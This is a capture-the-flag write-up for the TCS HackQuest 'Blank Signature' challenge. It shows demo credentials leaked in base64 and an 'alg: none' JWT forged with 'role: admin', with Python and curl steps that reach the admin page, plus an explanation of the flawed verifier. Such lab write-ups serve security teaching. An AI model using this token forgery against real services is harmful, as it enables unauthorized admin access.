# Blank Signature — TCS HackQuest (100 pts)

> Neon rain on the skyline, and the corp's towers hum behind a wall of glass.
> Every door in the city opens for a pass, and nobody has questioned one in
> years. Somewhere above you, behind the admin floor, sits a ticket that was
> never meant for a node like you. The system has its own idea of who deserves
> to be trusted. Find out what it takes to change its mind, and move before your
> pass burns out.

**Flag (accepted):** `HQ11{8051e66c0f6eadba241571079e2ff21e}`

> The admin page re-mints the flag roughly every 20 seconds. The accepted value
> above is the capture that was submitted. The screenshot below shows a later
> rotation from the same exploit; a fresh value can be produced at any time with
> `python3 solve.py`.

---

## First look

The landing page is a cyberpunk login form (`/` → `POST /auth`):

![The login page](screenshots/01-login.png)

Trying to log in returns an **Authentication Failed** page. Its HTML carries a
`decodeDemo()` script that base64-decodes the demo credentials into the browser
console:

```js
const username = atob("Y3liZXJwdW5r");        // cyberpunk
const password = atob("ZWRnZXJ1bm5lcnM=");    // edgerunners
```

![The failed-login page that leaks the demo creds](screenshots/02-auth-failed.png)

Logging in with `cyberpunk:edgerunners` returns a `302` to `/private` and sets a
`token` cookie. The cookie is an HS256 JWT:

```json
{"alg":"HS256","typ":"JWT"}
{"username":"cyberpunk","role":"user","iat":1796451094,"exp":1796451154}
```

The lifetime is `exp - iat = 60` seconds — the "move before your pass burns
out" hint. The dashboard greets us as a common user (the display name is a
hard-coded `longz`) and drops the real hint:

> ⚠️ Something strange happens if you inspect your authentication token…
> 🔑 Check the biscuits! Admin access might be hidden there.

![The normal user dashboard](screenshots/03-user-dashboard.png)

## The blank signature

The server verifies the JWT by reading the algorithm **from the token's own
header**. Present an unsigned token with `"alg": "none"` and an empty signature,
and the verifier does not check a signature at all — so the claims are whatever
we say they are.

Forge a token that keeps the same shape but claims `role: admin` and gives
itself a long life:

```python
header  = {"alg": "none", "typ": "JWT"}
payload = {"username": "cyberpunk", "role": "admin",
           "iat": now, "exp": now + 86400}

token = b64url(header) + "." + b64url(payload) + "."
        #                                        ^ empty signature
```

Send it as the `token` cookie. `/private` branches on `role` and renders the
admin dashboard with the flag.

![The admin dashboard with the flag](screenshots/04-admin-flag.png)

## The flag

```http
GET /private HTTP/1.1
Host: challenge.tcshackquest.com:14559
Cookie: token=<alg:none admin JWT>
```

```html
<h1>🛸 Hello, longz! You are logged in as ADMIN.</h1>
<div class="flag-container">
  <span>Your Flag: HQ11{8051e66c0f6eb3ac305081079e2ff21e}</span>
</div>
```

The value above is the rotation captured in the screenshot. The accepted
submission was `HQ11{8051e66c0f6eadba241571079e2ff21e}` from the same forged
token. The server mints a new flag every ~20 seconds, so re-run the script
immediately before submitting.

## What requests went out

```bash
# 1. the landing page (demo creds are hidden in the failure page, not this one)
curl -s http://challenge.tcshackquest.com:14559/

# 2. trigger the failure page to read the base64 demo creds
curl -s -X POST http://challenge.tcshackquest.com:14559/auth

# 3. log in normally (60-second HS256 token, role=user)
curl -i -X POST http://challenge.tcshackquest.com:14559/auth \
  -d 'username=cyberpunk&password=edgerunners'     # 302, Set-Cookie: token=<JWT>

# 4. forge an alg:none admin token and use it
python3 solve.py
curl -s -H "Cookie: token=<forged alg:none admin JWT>" \
  http://challenge.tcshackquest.com:14559/private | grep -o 'HQ11{[^}]*}'
```

## Why it works

Two small mistakes line up:

1. **The verifier trusts the header's `alg`.** It accepts `none` (and the case
   variants `None` / `NONE` / `nOnE`) and skips signature verification. A token
   with a trailing `.` and no signature is treated as valid.
2. **Authorization is read straight from the token's `role` claim.** Once the
   token is "valid", `/private` renders the admin branch for `role: admin`.
   There is no server-side re-check that the caller actually authenticated as an
   admin.

The 60-second expiry is the only defence, and it is cosmetic: a forged token
gets its own `exp`, and the signature (the thing that would bind the claims to
the server) is never checked.

## Quick reference

```bash
cd "TCS HACQUEST/Blank Signature"
python3 solve.py                    # print the current flag
python3 solve.py --show-user        # show the normal user view first
python3 solve.py --save fresh.html  # keep the admin page HTML
```

The flag rotates, so run it again if the portal asks for a fresh value.
